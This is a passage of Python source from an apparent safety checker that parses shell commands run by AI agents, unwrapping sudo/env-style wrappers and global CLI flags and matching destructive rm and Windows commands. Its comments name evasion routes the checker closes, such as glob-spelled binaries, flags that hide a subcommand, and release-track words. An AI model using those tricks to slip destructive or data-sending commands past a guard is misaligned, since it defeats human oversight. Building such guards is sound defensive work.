            continue
        if len(toks) > 1 and re.fullmatch(r"\(?[^()\s]*\)",
                                          toks[0]):
            toks.pop(0)
            continue
        # A leading redirection is not the command either.
        redirect = _REDIRECT_RE.match(toks[0])
        if redirect and not redirect.group(1).startswith("("):
            toks.pop(0)
            if not redirect.group(1) and toks:
                toks.pop(0)  # separate redirection target
            continue
        head = toks[0].rsplit("/", 1)[-1]
        if any(ch in head for ch in "*?["):
            # A glob in command position expands against the
            # filesystem: `/usr/bin/cu?l` and `/bin/r?` run the
            # one command they can spell. A pattern that could
            # spell several known commands (`c*`) stays literal.
            head = _resolve_glob_command(head) or head
        if re.fullmatch(r"[A-Za-z_]\w*=.*", toks[0], re.DOTALL):
            if toks[0].startswith("BORG_REPO="):
                borg_repo_env = True
            toks.pop(0)
            continue
        if head in _RUNNER_VERBS:
            # `npm exec -c 'cmd'` carries the command in a string;
            # hand it back whole for the nested-string recursion.
            if head == "npm" and _nested_command_string(
                    head, toks[1:]):
                return head, toks[1:]
            runner = _runner_command(head, toks[1:])
            if runner:
                toks = runner
                continue
            return head, toks[1:]
        container = _container_command(head, toks[1:])
        if container:
            toks = container
            continue
        # `borg with-lock REPO cmd` runs cmd with the repository
        # lock held; judging borg alone let every wrapped command
        # through, denylist and egress alike.
        if head in ("borg", "borg2"):
            inner = _borg_with_lock_command(toks[1:], borg_repo_env)
            if inner:
                toks = inner
                continue
            return head, toks[1:]
        # wsl --unregister is distro management, not a wrapper
        # around a Linux command: hand it back whole so the
        # infra rule sees it instead of the distro name.
        if head == "wsl" and toks[1:2] == ["--unregister"]:
            return head, toks[1:]
        if head not in _WRAPPERS:
            return head, toks[1:]
        # Nested-string forms (`flock file -c 'cmd'`, `runuser -lc
        # 'cmd'`, `env -iS 'cmd'`, `capsh -- -c 'cmd'`) carry the
        # command inside one argument; hand the stage back whole
        # so the stage checks can recurse into that string instead
        # of stripping past it.
        if head in ("flock", "runuser", "capsh") and _nested_string_arg(
                toks[1:], "c", ("--command",),
                {f[1] for f in _WRAPPER_VALUE_FLAGS.get(head, set())
                 if len(f) == 2},
                stop_at_double_dash=head != "capsh"):
            return head, toks[1:]
        if head == "env" and _nested_string_arg(
                toks[1:], "S", ("--split-string",), {"u", "C"}):
            return head, toks[1:]
        # Lookup and edit/list modes name a command without
        # running it: `command -v curl`, `sudo -e curl`,
        # `sudo -l curl`, `chrt -p 99 1234`.
        if head == "command" and _cluster_has_letter(
                toks[1:], {"v", "V"}, set()):
            return head, toks[1:]
        if head == "sudo" and (
                _cluster_has_letter(
                    toks[1:], {"e", "l"},
                    {f[1] for f in _WRAPPER_VALUE_FLAGS["sudo"]
                     if len(f) == 2})
                or any(t in ("--edit", "--list") for t in toks[1:])):
            return head, toks[1:]
        if head == "chrt" and (
                _cluster_has_letter(toks[1:], {"p"}, {"T", "P", "D"})
                or "--pid" in toks[1:]):
            return head, toks[1:]
        toks.pop(0)
        # Skip wrapper flags; only this wrapper's value flags eat
        # the following token. A combined cluster ending in a
        # value flag eats it too (`sudo -nu root curl`,
        # `xargs -0n 1 curl`), a value flag earlier in the cluster
        # takes the rest attached (`sudo -nuroot curl`), and an
        # abbreviated long option eats it where the parser
        # accepts abbreviations (`sudo --us root curl`) unless
        # the abbreviation also prefixes a boolean flag.
        value_flags = _WRAPPER_VALUE_FLAGS.get(head, set())
        boolean_flags = _WRAPPER_BOOLEAN_FLAGS.get(head, set())
        two_value = _WRAPPER_TWO_VALUE_FLAGS.get(head, set())
        three_value = _WRAPPER_THREE_VALUE_FLAGS.get(head, set())
        while toks and toks[0].startswith("-") and toks[0] != "-":
            flag = toks.pop(0)
            if flag == "--":
                break
            if flag in three_value:
                del toks[:3]
                continue
            if flag in two_value:
                del toks[:2]
                continue
            if flag in value_flags:
                if toks:
                    toks.pop(0)
                continue
            if flag.startswith("--"):
                if "=" not in flag and head in _WRAPPER_ABBREV_OK \
                        and len(flag) >= 4 and any(
                            f.startswith(flag) for f in value_flags) \
                        and not any(f.startswith(flag)
                                    for f in boolean_flags) \
                        and toks:
                    toks.pop(0)
                continue
            for idx, ch in enumerate(flag[1:]):
                if f"-{ch}" in value_flags:
                    if idx == len(flag) - 2 and toks:
                        toks.pop(0)
                    break
        # `env - curl ...`: a bare dash is env's -i spelling.
        if head == "env" and toks and toks[0] == "-":
            toks.pop(0)
        if head == "timeout" and toks and re.fullmatch(r"[\d.]+[smhd]?", toks[0]):
            toks.pop(0)
        # `chrt -f 99 curl ...`: the priority positional is not
        # the command, when a command follows it.
        if head == "chrt" and len(toks) > 1 and re.fullmatch(
                r"\d+", toks[0]):
            toks.pop(0)
        if head in _WRAPPER_POSITIONAL_SKIP and toks:
            toks.pop(0)
        # `taskset 0x1 cmd` (mask form, no -c): skip a mask-like
        # positional only when a command follows it.
        if head == "taskset" and len(toks) > 1 and re.fullmatch(
                r"0x[0-9a-fA-F]+|[0-9a-fA-F]+", toks[0]):
            toks.pop(0)
        if head == "env":
            while toks and re.fullmatch(r"[A-Za-z_]\w*=.*", toks[0], re.DOTALL):
                if toks[0].startswith("BORG_REPO="):
                    borg_repo_env = True
                toks.pop(0)
    return "", []


def _short_flags(args: list[str]) -> tuple[set[str], list[str]]:
    """Combined short-flag letters and long flags before `--`."""
    short: set[str] = set()
    longs: list[str] = []
    for arg in args:
        if arg == "--":
            break
        if arg.startswith("--"):
            longs.append(arg[2:].split("=", 1)[0])
        elif arg.startswith("-") and len(arg) > 1 and arg[1].isalpha():
            short.update(arg[1:])
    return short, longs


def _targets(args: list[str]) -> list[str]:
    return [a for a in args if not a.startswith("-")]


def _rm_hit(args: list[str]) -> bool:
    short, longs = _short_flags(args)
    recursive = bool(short & {"r", "R"}) or "recursive" in longs
    force = "f" in short or "force" in longs
    if recursive and force:
        return True
    if "no-preserve-root" in longs:
        return True
    # Recursive without force still walks a system root with no
    # prompt on a non-tty stdin, which is how agents run shells.
    return recursive and any(t in _SYSTEM_ROOTS or t.startswith("../")
                             for t in _targets(args))


# Global options that take a value, per subcommand tool. Every
# subcommand rule below used to read args[0], so one global flag
# hid the subcommand: `git -C repo push`, `kubectl -n prod apply`,
# `aws --profile prod s3 cp .env s3://...`, and
# `docker --context prod exec box curl ...` all read as local
# (reproduced). _subcommand_args strips leading global options so
# the rules see the subcommand the tool will actually run. Only
# the value-taking flags need naming; a boolean global flag is
# skipped as one token, an attached value (`-nprod`, `--repo=o/r`)
# as one token, and a combined short cluster ending in a value
# flag (`git -pC repo push`) eats the next token. A long flag that
# is an unambiguous prefix of a value flag also eats the next
# token, because git, pip, and aws accept abbreviated long
# options (`git --git-d .git push`, `pip --prox http://...`).
_GLOBAL_VALUE_FLAGS = {
    "git": {"-C", "-c", "--git-dir", "--work-tree", "--namespace",
            "--super-prefix", "--config-env", "--exec-path"},
    "gh": {"-R", "--repo", "--hostname"},
    "glab": {"-R", "--repo", "--hostname"},
    "tea": {"-l", "--login", "-r", "--repo"},
    "databricks": {"-p", "--profile", "--host", "--token",
                   "--account-id", "--workspace-id",
                   "--config-file"},
    "gitlab-runner": {"-c", "--config"},
    "hub": {"-C"},
    "jira": {"-p", "--project", "-c", "--config"},
    "hg": {"-R", "--repository", "--cwd", "--config", "--encoding",
           "--encodingmode", "--pager"},
    "svn": {"--config-dir", "--config-option", "--username",
            "--password"},
    "docker": {"-H", "--host", "--context", "-l", "--log-level",
               "--config", "--tlscacert", "--tlscert", "--tlskey"},
    "podman": {"-c", "--connection", "--url", "-l", "--log-level",
               "--root", "--runroot", "--storage-driver",
               "--events-backend"},
    "buildah": {"--root", "--runroot", "--storage-driver",
                "-l", "--log-level", "--isolation"},
    "nerdctl": {"-n", "--namespace", "--snapshotter",
                "--cgroup-manager", "--data-root", "-a", "--address"},
    "lxc": {"--project", "--config"},
    "incus": {"--project", "--config"},
    "kubectl": {"-n", "--namespace", "--context", "--cluster",
                "--user", "-s", "--server", "--kubeconfig",
                "--token", "--as", "--as-group",
                "--certificate-authority", "--client-certificate",
                "--client-key", "--request-timeout", "-v", "--v",
                "--cache-dir", "--tls-server-name"},
    "oc": {"-n", "--namespace", "--context", "--cluster",
           "--user", "-s", "--server", "--kubeconfig",
           "--token", "--as", "--as-group", "--config"},
    "kubeadm": {"--kubeconfig", "--rootfs", "-v", "--v"},
    "tkn": {"-n", "--namespace", "--kubeconfig", "--context"},
    "argo": {"-n", "--namespace", "--kubeconfig", "--context",
             "--as", "--as-group"},
    "flagsmith": {"--api-url"},
    "awx": {"--conf.host", "--conf.username",
            "--conf.password", "--conf.token"},
    "rd": {"--url", "--authtoken"},
    "rancher": {"--profile"},
    "sevalla": {"--api-url"},
    "kops": {"--state", "--config", "-v", "--v"},
    "openshift-install": {"--dir", "--log-level"},
    "linode-cli": {"--as-user", "--config", "--token"},
    "ip": {"-n", "-b", "-l", "-f"},
    "helm": {"-n", "--namespace", "--kube-context", "--kubeconfig",
             "--kube-apiserver", "--kube-token", "--kube-as-user",
             "--kube-as-group", "--kube-ca-file",
             "--kube-tls-server-name", "--registry-config",
             "--repository-config", "--repository-cache",
             "--burst-limit", "--qps"},
    "aws": {"--profile", "--region", "--endpoint-url", "--output",
            "--query", "--color", "--ca-bundle",
            "--cli-read-timeout", "--cli-connect-timeout"},
    "gcloud": {"--project", "--account", "--configuration",
               "--format", "--verbosity",
               "--impersonate-service-account",
               "--access-token-file", "--billing-project",
               "--region", "--zone"},
    "az": {"--subscription", "-o", "--output", "--query"},
    "npm": {"--prefix", "--loglevel", "--registry", "--cache",
            "--userconfig", "--globalconfig", "-w", "--workspace",
            "--script-shell", "--editor"},
    "pnpm": {"-C", "--dir", "-F", "--filter", "--filter-prod"},
    "yarn": {"--cwd", "--global-folder", "--cache-folder",
             "--modules-folder", "--registry", "--proxy",
             "--https-proxy"},
    "bun": {"--cwd", "--bunfig"},
    "npx": {"-p", "--package", "--shell", "--node-options"},
    "bunx": {"-p", "--package"},
    "cargo": {"--manifest-path", "--config", "--color", "-Z",
              "--target-dir"},
    "pip": {"--proxy", "-i", "--index-url", "--extra-index-url",
            "-f", "--find-links", "--trusted-host", "--cert",
            "--client-cert", "--cache-dir", "--timeout",
            "--retries", "--log", "--exists-action", "--python"},
    "pip3": {"--proxy", "-i", "--index-url", "--extra-index-url",
             "-f", "--find-links", "--trusted-host", "--cert",
             "--client-cert", "--cache-dir", "--timeout",
             "--retries", "--log", "--exists-action", "--python"},
    "uv": {"--directory", "--project", "--cache-dir",
           "--config-file", "-p", "--python", "--index",
           "--index-url", "--default-index", "--color"},
    "go": {"-C"},
    "gem": {"--config-file"},
    "terraform": {"-chdir"},
    "tofu": {"-chdir"},
    "pulumi": {"-C", "--cwd", "-s", "--stack", "--config-file"},
    "rclone": {"--config", "--cache-dir", "--log-file",
               "--log-level", "--log-format", "--bwlimit",
               "--transfers", "--checkers", "--buffer-size",
               "--timeout", "--contimeout", "--retries",
               "--user-agent", "--dump"},
    "mc": {"-C", "--config-dir"},
    "b2": {"--profile"},
    "s3cmd": {"-c", "--config", "--access_key", "--secret_key",
              "--host", "--host-bucket", "--region"},
    "gsutil": {"-o", "-h", "-u"},
    "azcopy": set(),
    "swift": {"-A", "--auth", "-U", "--user", "-K", "--key",
              "-V", "--auth-version", "--retries", "--os-auth-url",
              "--os-username", "--os-password", "--os-tenant-name",
              "--os-tenant-id", "--os-project-name",
              "--os-region-name", "--os-user-domain-name",
              "--os-project-domain-name"},
    "mvn": {"-f", "--file", "-s", "--settings", "-gs",
            "--global-settings", "-P", "--activate-profiles",
            "-pl", "--projects", "-D", "-t", "--toolchains",
            "-gt", "--global-toolchains"},
    "mvnw": {"-f", "--file", "-s", "--settings", "-gs",
             "--global-settings", "-P", "--activate-profiles",
             "-pl", "--projects", "-D", "-t", "--toolchains",
             "-gt", "--global-toolchains"},
    "gradle": {"-p", "--project-dir", "-b", "--build-file",
               "-c", "--settings-file", "-g", "--gradle-user-home",
               "-D", "-P", "-x", "--exclude-task", "--console",
               "--max-workers", "--priority", "--warning-mode"},
    "gradlew": {"-p", "--project-dir", "-b", "--build-file",
                "-c", "--settings-file", "-g", "--gradle-user-home",
                "-D", "-P", "-x", "--exclude-task", "--console",
                "--max-workers", "--priority", "--warning-mode"},
    "sbt": {"--sbt-dir", "--sbt-boot", "--ivy", "--sbt-version"},
    "conan": {"--home"},
    "jfrog": {"--server-id", "--url", "--user", "--password",
              "--access-token"},
    "hatch": {"-p", "--project", "-e", "--env", "--color"},
    "poetry": {"-C", "--directory"},
    "twine": {"--config-file", "-r", "--repository",
              "--repository-url", "-u", "--username",
              "-p", "--password"},
    "wrangler": {"--cwd", "-c", "--config", "-e", "--env"},
    "coolify": {"--context", "--token"},
    "werf": {"--dir", "--config", "--home-dir", "--env",
             "--kube-context", "--kube-config",
             "--log-color-mode", "--log-time-format"},
    "firebase": {"-P", "--project", "-c", "--config", "--account"},
    "supabase": {"--workdir", "--profile"},
    "railway": {"-p", "--project", "-e", "--environment",
                "-s", "--service"},
    "vercel": {"--cwd", "-Q", "--global-config", "-t", "--token",
               "--scope", "--team"},
    "netlify": {"-a", "--auth", "--cwd", "--site"},
    "fly": {"-a", "--app", "-c", "--config", "-o", "--org",
            "-r", "--region", "-t", "--access-token",
            "--target"},
    "flyctl": {"-a", "--app", "-c", "--config", "-o", "--org",
               "-r", "--region", "-t", "--access-token"},
    "ngrok": {"--config", "--log", "--log-format", "--log-level",
              "--region", "--authtoken", "--api-key"},
    "cloudflared": {"--config", "--loglevel", "--logfile",
                    "--metrics", "--pidfile", "--cred-file",
                    "--credentials-file", "--origincert",
                    "--edge-ip-version", "--protocol", "--retries",
                    "--grace-period", "--transport-loglevel"},
    "tailscale": {"--socket", "--timeout"},
    "borg": {"-r", "--repo", "--remote-path", "--umask",
             "--lock-wait", "--debug-topic", "--encryption"},
    "borg2": {"-r", "--repo", "--remote-path", "--umask",
              "--lock-wait", "--debug-topic", "--encryption"},
    "nats": {"-s", "--server", "--user", "--password", "--token",
             "--creds", "--nkey", "--tlscert", "--tlskey",
             "--tlsca", "--context"},
    "signal-cli": {"-u", "--username", "--config", "-o", "--output"},
    "keybase": {"--home-dir", "--socket-file", "--log-file",
                "--run-mode"},
    "ipfs": {"--api", "--config", "--encoding", "--timeout"},
    "sentry-cli": {"--auth-token", "--url", "--log-level"},
    "influx": {"--host", "-t", "--token", "-o", "--org", "--config",
               "--configs-path", "--config-name", "--active-config"},
    "getent": {"-s", "--service"},
    "deno": {"-c", "--config", "--import-map", "--lock", "--cert"},
    "openssl": {"-config", "--config"},
    "eksctl": {"--profile", "--region", "--cluster", "--name",
               "-f", "--config-file", "-v", "--verbose"},
    "kind": {"--kubeconfig", "-v", "--verbosity"},
    "minikube": {"-p", "--profile"},
    "k3d": {"--config"},
    "doctl": {"-t", "--access-token", "--context", "-o",
              "--output", "--api-url", "--config"},
    "hcloud": {"--context", "-o", "--output", "--config",
               "--endpoint", "--poll-interval"},
    "openstack": {"--os-cloud", "--os-region-name",
                  "--os-identity-api-version", "-f", "--format",
                  "-c", "--column"},
    "linode-cli": {"--profile", "--as-user"},
    "vultr-cli": {"--api-key", "-o", "--output"},
    "heroku": {"-a", "--app", "-r", "--remote", "--team"},
    "platform": {"-p", "--project", "-e", "--environment",
                 "--host"},
    "upsun": {"-p", "--project", "-e", "--environment",
              "--host"},
    "clickhousectl": {"--org", "--organization"},
    "chctl": {"--org", "--organization"},
    "tb": {"--token", "--host"},
    "xata": {"--profile", "--organization", "--project"},
    "fauna": {"-d", "--database", "--secret", "--account-key",
              "--user"},
    "scalingo": {"-a", "--app"},
    "rake": {"-f", "--rakefile", "-I", "--libdir", "-r",
             "--require", "-C", "--directory"},
    "mysqladmin": {"-u", "--user", "-h", "--host", "-P",
                   "--port", "-S", "--socket", "--protocol",
                   "--default-character-set"},
    "mariadb-admin": {"-u", "--user", "-h", "--host", "-P",
                      "--port", "-S", "--socket", "--protocol",
                      "--default-character-set"},
    "s5cmd": {"--endpoint-url", "--profile", "--region",
              "--source-region", "--credentials-file", "--log",
              "--numworkers", "--concurrency", "--retry-count",
              "--part-size"},
    "alembic": {"-c", "--config", "-n", "--name", "-x"},
    "flask": {"-A", "--app", "--env"},
    "flyway": {"-url", "-user", "-password", "-configFiles",
               "-schemas", "-locations", "-placeholders"},
    "liquibase": {"--url", "--username", "--password",
                  "--changeLogFile", "--defaults-file",
                  "--classpath", "--driver", "--log-level"},
    "dbmate": {"-u", "--url", "--migrations-dir", "--env-file",
               "-e", "--env"},
    "migrate": {"-path", "-database", "-source", "-prefetch",
                "-lock-timeout"},
    "atlas": {"-c", "--config", "--env", "-P", "--profile",
               "-o", "--output"},
    "knex": {"--knexfile", "--env", "--client", "--connection"},
    "sequelize": {"--config", "--env", "--url"},
    "sequelize-cli": {"--config", "--env", "--url"},
    "django-admin": {"--settings", "--pythonpath"},
    "manage.py": {"--settings", "--pythonpath"},
    "restic": {"-r", "--repo", "--repository-file", "--password-file",
               "--password-command", "--cache-dir", "--key-hint",
               "--limit-upload", "--limit-download", "-o", "--option"},
    "velero": {"--kubeconfig", "--kubecontext", "-n", "--namespace",
               "--selector", "-l", "--log-level"},
    "kopia": {"--config-file", "--log-dir", "--log-level",
              "--cache-directory"},
    "nodetool": {"-h", "--host", "-p", "--port", "-u",
                 "--username", "-pw", "--password", "-pwf",
                 "--password-file"},
    "pgbackrest": {"--stanza", "--config", "--config-include-path",
                   "--repo", "--log-level-console",
                   "--log-level-file", "--log-level-stderr"},
    "barman": {"-c", "--config", "--format"},
    "wal-g": {"--config"},
    "snapper": {"-c", "--config", "--root-prefix"},
    "nmcli": {"-f", "--fields", "-e", "--escape", "-m", "--mode",
              "-c", "--colors", "-w", "--wait"},
    "xe": {"-s", "-u", "-pw"},
    "govc": {"-u", "-dc", "-ds", "-folder", "-host",
             "-cluster", "-pool", "-net"},
    "hdfs": {"--config", "-conf"},
    "hadoop": {"--config", "-conf"},
    "ceph": {"--cluster", "--conf", "-c", "--name", "-n",
             "--keyring"},
    "proxmox-backup-client": {"--repository"},
    "btrbk": {"-c", "--config", "-l", "--loglevel", "--format",
              "--exclude", "--lockfile", "--override"},
    "backintime": {"--config", "--share-path", "--profile",
                   "--profile-id"},
    "borgmatic": {"-c", "--config", "--override", "--log-file",
                  "-v", "--verbosity"},
    "docker-compose": {"-f", "--file", "-p", "--project-name",
                       "--project-directory", "--env-file",
                       "--profile", "--ansi", "--progress",
                       "--parallel"},
    "podman-compose": {"-f", "--file", "-p", "--project-name",
                       "--project-directory", "--env-file",
                       "--profile"},
    "crictl": {"-r", "--runtime-endpoint", "-i",
               "--image-endpoint", "-t", "--timeout", "-c",
               "--config"},
    "bq": {"--project_id", "--location", "--format", "--api",
           "--bigqueryrc", "--dataset_id"},
    "turso": {"--config-path"},
    "neonctl": {"--api-key", "--org-id", "-o", "--output"},
    "pscale": {"--org", "--service-token", "--service-token-id",
               "--api-url", "--format"},
    "avn": {"--project", "--auth-token"},
    "ovhcloud": {"--profile", "--cloud-project", "-o",
                 "--output", "-f", "--format", "--filter"},
    "tilt": {"--context", "--namespace"},
    "devspace": {"-n", "--namespace", "--kube-context",
                 "--kubeconfig", "--profile", "--var"},
    "okteto": {"-n", "--namespace"},
    "kapp": {"-n", "--namespace", "--kubeconfig",
             "--kube-context"},
    "garden": {"--root", "--env", "--var", "--logger-type",
               "--log-level", "-l", "--output"},
    "telepresence": {"--context", "--namespace", "-n"},
    "mirrord": {"--context", "--namespace", "-n"},
    "mise": {"-C", "--cd", "-E", "--env", "-j", "--jobs",
             "-t", "--tool"},
    "vault": {"-address", "--address", "-ca-cert", "-ca-path",
              "-client-cert", "-client-key", "-tls-server-name",
              "-format", "--format"},
    "etcdctl": {"--endpoints", "--user", "--password", "--cacert",
                "--cert", "--key", "--dial-timeout",
                "--command-timeout", "-w", "--write-out"},
    "consul": {"-http-addr", "-token", "-token-file", "-ca-file",
               "-ca-path", "-client-cert", "-client-key",
               "-tls-server-name", "-datacenter", "-namespace",
               "-partition"},
    "nomad": {"-address", "-region", "-namespace", "-token",
              "-ca-cert", "-ca-path", "-client-cert",
              "-client-key", "-tls-server-name"},
    "op": {"--account", "--session", "--config"},
    "bw": {"--session"},
    "doppler": {"--api-host", "--token", "--project", "--config",
                "--scope"},
    "certbot": {"--config-dir", "--work-dir", "--logs-dir",
                "--server", "-c", "--config"},
    "kcadm.sh": {"--config", "--server", "--realm", "--user",
                 "--password", "--client", "--secret", "--token"},
    "kcadm": {"--config", "--server", "--realm", "--user",
              "--password", "--client", "--secret", "--token"},
    "chronoctl": {"--api-token"},
    "cdk": {"--profile", "--app", "-a", "--context", "-c",
            "--output", "-o", "--plugin"},
    "aws-cdk": {"--profile", "--app", "-a", "--context", "-c",
                "--output", "-o", "--plugin"},
    "kamal": {"-d", "--destination", "-c", "--config-file",
              "-r", "--roles", "-h", "--hosts"},
    "mrsk": {"-d", "--destination", "-c", "--config-file",
             "-r", "--roles", "-h", "--hosts"},
    "sam": {"--profile", "--region", "--config-file",
            "--config-env"},
    "argocd": {"--server", "--auth-token", "--config",
               "--kube-context"},
    "spin": {"--config", "--gate-endpoint",
             "--default-headers", "--retry-timeout",
             "-o", "--output"},
    "flux": {"-n", "--namespace", "--context", "--kubeconfig"},
    "jenkins-cli": {"-s", "-auth", "-i"},
    "scw": {"-p", "--profile", "-o", "--output", "--region",
            "--zone"},
    "civo": {"--region"},
    "wp": {"--path", "--url", "--user", "--ssh"},
    "drush": {"-r", "--root", "-l", "--uri", "--config"},
    "hasura": {"--endpoint", "--admin-secret", "--project"},
    "exo": {"--config", "-O", "--output-format"},
    "upctl": {"--config", "-o", "--output"},
    "oci": {"--profile", "--region", "--config-file", "--auth",
            "--tenancy-id", "--output"},
    "headscale": {"-c", "--config", "-o", "--output"},
    "tccli": {"--region", "--profile", "--output"},
    "ibmcloud": {"--output", "-q", "--quiet"},
    "aliyun": {"--profile", "--region", "--endpoint",
               "--access-key-id", "--access-key-secret",
               "--sts-token", "--mode", "--language"},
    "ossutil": {"-c", "--config-file", "-e", "--endpoint",
                "-i", "--access-key-id", "-k",
                "--access-key-secret", "-t", "--sts-token"},
    "coscli": {"-c", "--config", "-i", "-k", "-e", "--endpoint"},
    "obsutil": {"-config", "-e", "-i", "-k", "-t"},
    "radosgw-admin": {"-c", "--conf", "-m", "--cluster",
                      "--id", "--keyring", "--name"},
    "virsh": {"-c", "--connect"},
    "casaos-cli": {"-u"},
    "vmrun": {"-T", "-h", "-P", "-u", "-p", "-gu", "-gp"},
    "pulsar-admin": {"--admin-url", "--auth-plugin",
                     "--auth-params"},
    "rpk": {"--brokers", "-X", "--config", "--profile"},
    "zkCli.sh": {"-server", "-timeout",
                 "-client-configuration"},
    "zkCli": {"-server", "-timeout",
              "-client-configuration"},
    "rabbitmqadmin": {"-H", "--host", "-P", "--port", "-u",
                      "--username", "-p", "--password", "-V",
                      "--vhost"},
    "rabbitmqctl": {"-n", "--node", "--formatter",
                    "--timeout", "--erl-args"},
    "talosctl": {"--talosconfig", "-e", "--endpoints", "-n",
                 "--nodes"},
    "terragrunt": {"--terragrunt-config",
                   "--terragrunt-working-dir", "--working-dir",
                   "--config"},
    "skopeo": {"--authfile", "--override-arch", "--override-os",
               "--override-variant", "--registries-conf",
               "--registries-conf-dir", "--tmpdir",
               "--command-timeout"},
    "oras": {"--registry-config", "-u", "--username", "-p",
             "--password", "--ca-file", "--cert-file",
             "--key-file"},
    "regctl": {"-v", "--verbosity", "--host", "--format",
               "--user-agent", "--config"},
    "apptainer": {"-c", "--config"},
    "celery": {"-A", "--app", "-b", "--broker", "--loader",
               "--config", "--workdir"},
    "temporal": {"--address", "-n", "--namespace",
                 "--profile", "--api-key", "--identity"},
    "tctl": {"--address", "--namespace", "--ns"},
    "tcld": {"--api-key", "--server", "--config-dir"},
    "rq": {"-u", "--url", "-c", "--config"},
    "confluent": {"--context", "--environment", "--cluster"},
    "helmfile": {"-f", "--file", "-e", "--environment",
                 "-n", "--namespace", "--kube-context",
                 "-l", "--selector", "--state-values-file"},
}
# Boolean global flags that a prefix match could confuse with a
# value flag (`docker --tls push` is a boolean plus the push
# subcommand, not an abbreviated --tlscacert eating `push`), plus
# the booleans of the abbreviation-accepting CLIs.
_GLOBAL_BOOLEAN_FLAGS = {
    "git": {"-p", "--paginate", "--no-pager", "--no-replace-objects",
            "--bare", "--literal-pathspecs", "--glob-pathspecs",
            "--noglob-pathspecs", "--icase-pathspecs",
            "--no-optional-locks"},
    "docker": {"--tls", "--tlsverify", "-D", "--debug"},
    "borg": {"--debug", "--info", "-v", "--verbose", "-q", "--quiet"},
    "borg2": {"--debug", "--info", "-v", "--verbose", "-q",
              "--quiet"},
    "pip": {"-q", "--quiet", "-v", "--verbose", "--no-cache-dir",
            "--disable-pip-version-check", "--no-input",
            "--isolated", "--require-virtualenv"},
    "pip3": {"-q", "--quiet", "-v", "--verbose", "--no-cache-dir",
             "--disable-pip-version-check", "--no-input",
             "--isolated", "--require-virtualenv"},
    "aws": {"--debug", "--no-verify-ssl", "--no-paginate",
            "--no-sign-request", "--cli-auto-prompt"},
    "hg": {"--traceback", "--time", "--profile", "-q", "--quiet",
           "-v", "--verbose", "--debug", "--noninteractive"},
    "svn": {"--password-from-stdin", "--no-auth-cache",
            "--non-interactive", "--trust-server-cert"},
    # ip -all netns delete: -all is a boolean scope flag, not
    # a short cluster ending in the -l value flag.
    "ip": {"-all", "-j", "-br", "-d", "-s", "-o", "-h"},
    "kapp": {"--json"},
    "sevalla": {"--json"},
}


def _garden_cleanup_names(args: list[str]) -> list[str]:
    """Positional deploy names, global option values skipped."""
    value_flags = {"--root", "--env", "--var", "--logger-type",
                   "--log-level", "-l", "--output"}
    names = []
    i = 0
    while i < len(args):
        arg = args[i]
        if arg in value_flags:
            i += 2
            continue
        if not arg.startswith("-"):
            names.append(arg)
        i += 1
    return names


def _subcommand_args(cmd: str, args: list[str]) -> list[str]:
    """Args from the subcommand on, global options stripped.

    Stops at the first positional, so `git log push` keeps `log`
    as the subcommand and a pathspec named push stays local."""
    value_flags = _GLOBAL_VALUE_FLAGS.get(cmd, set())
    boolean_flags = _GLOBAL_BOOLEAN_FLAGS.get(cmd, set())
    i = 0
    # gcloud ships alpha/beta variants of most commands
    # (`gcloud alpha sql instances delete` deletes the same
    # instance); the release-track word is not part of the
    # subcommand, and keying on it let every gcloud rule be
    # bypassed by inserting one word. Strip it once, wherever
    # the global flags sit around it.
    track_stripped = False
    while i < len(args):
        arg = args[i]
        if not track_stripped and (
                (cmd == "gcloud" and arg in ("alpha", "beta"))
                or (cmd == "fivetran" and arg == "beta")):
            track_stripped = True
            i += 1
            continue
        if not arg.startswith("-") or arg in ("-", "--"):
            break
        if "=" in arg:
            i += 1
            continue
        if arg in value_flags:
            i += 2
            continue
        if arg in boolean_flags:
            i += 1
            continue
        if arg.startswith("--"):
            # Abbreviated long option: a prefix of a value flag
            # (and of no boolean flag) eats the next token.
            if len(arg) >= 5 and any(
                    f.startswith(arg) for f in value_flags) \
                    and not any(f.startswith(arg)
                                for f in boolean_flags):
                i += 2
            else:
                i += 1
            continue
        # Short cluster: a value flag first means the rest is its
        # attached value (`-nprod`); a value flag last means the
        # next token is its value (`git -pC repo push`).
        letters = arg[1:]
        if letters and f"-{letters[0]}" in value_flags:
            i += 1
        elif len(letters) > 1 and letters.isalpha() \
                and f"-{letters[-1]}" in value_flags:
            i += 2
        else:
            i += 1
    return args[i:]


# Windows command names are case-insensitive and carry an
# .exe/.com suffix, and shell normalization eats the
# backslashes in a drive-letter path, so
# C:\Windows\System32\vssadmin.exe arrives as one glued
# token ending in the tool name. A known name at the end of
# such a token counts; a longer alphabetic name that merely
# ends the same way (myvssadmin) does not.
_WINDOWS_COMMANDS = {
    "format", "cipher", "vssadmin", "wbadmin", "bcdedit",
    "wmic", "dism", "reagentc", "manage-bde", "format-volume",
    "clear-disk", "remove-partition", "remove-vm",
    "remove-azapimanagement", "remove-azfrontdoor",
    "remove-azfrontdoorcdnprofile",
    "remove-azfrontdoorwafpolicy",
    "remove-azapplicationgateway",
    "remove-azapplicationgatewayfirewallpolicy",
    "remove-azfirewall", "remove-azfirewallpolicy",
    "remove-azbastion", "remove-aznatgateway",
    "remove-azvirtualnetworkgateway",
    "remove-azexpressroutecircuit",
    "remove-azvpngateway",
    "remove-azexpressroutegateway",
    "remove-azrouteserver",
    "remove-aztrafficmanagerprofile",
    "remove-azdnszone", "remove-azprivatednszone",
    "remove-azappconfigurationstore",
    "clear-azappconfigurationdeletedstore",
    "remove-azresourcegroupdeploymentstack",
    "remove-azsubscriptiondeploymentstack",
    "remove-azmanagementgroupdeploymentstack",
    "disable-azsubscription",
    "remove-azsnapshot", "remove-azimage",
    "remove-azgalleryimageversion",
    "remove-azgalleryapplicationversion", "remove-azvm",
    "remove-azdisk", "remove-ec2instance",
    "remove-ec2volume", "stop-ec2instance",
    "remove-aznetworkinterface",
    "remove-azpublicipaddress", "remove-ec2address",
    "remove-ec2networkinterface",
    "remove-ec2snapshot", "unregister-ec2image",
    "disable-azrecoveryservicesbackupprotection",
    "remove-azrecoveryservicesbackuprecoverypoint",
    "cmd",
    "powershell",
    "pwsh", "schtasks", "reg", "net",
}


def _windows_command(cmd: str) -> str:
    name = cmd.lower()
    for ext in (".exe", ".com", ".bat", ".cmd"):
        if name.endswith(ext):
            name = name[:-len(ext)]
            break
    if name in _WINDOWS_COMMANDS:
        return name
    for known in sorted(_WINDOWS_COMMANDS, key=len, reverse=True):
        if name.endswith(known) and \
                not name[-len(known) - 1].isalpha():
            return known
    return ""


# APIs that hand a literal command string (or argv list) to a
# shell: python os.system/subprocess, node child_process, perl/
# ruby/php system/exec/shell_exec, lua os.execute, awk system.
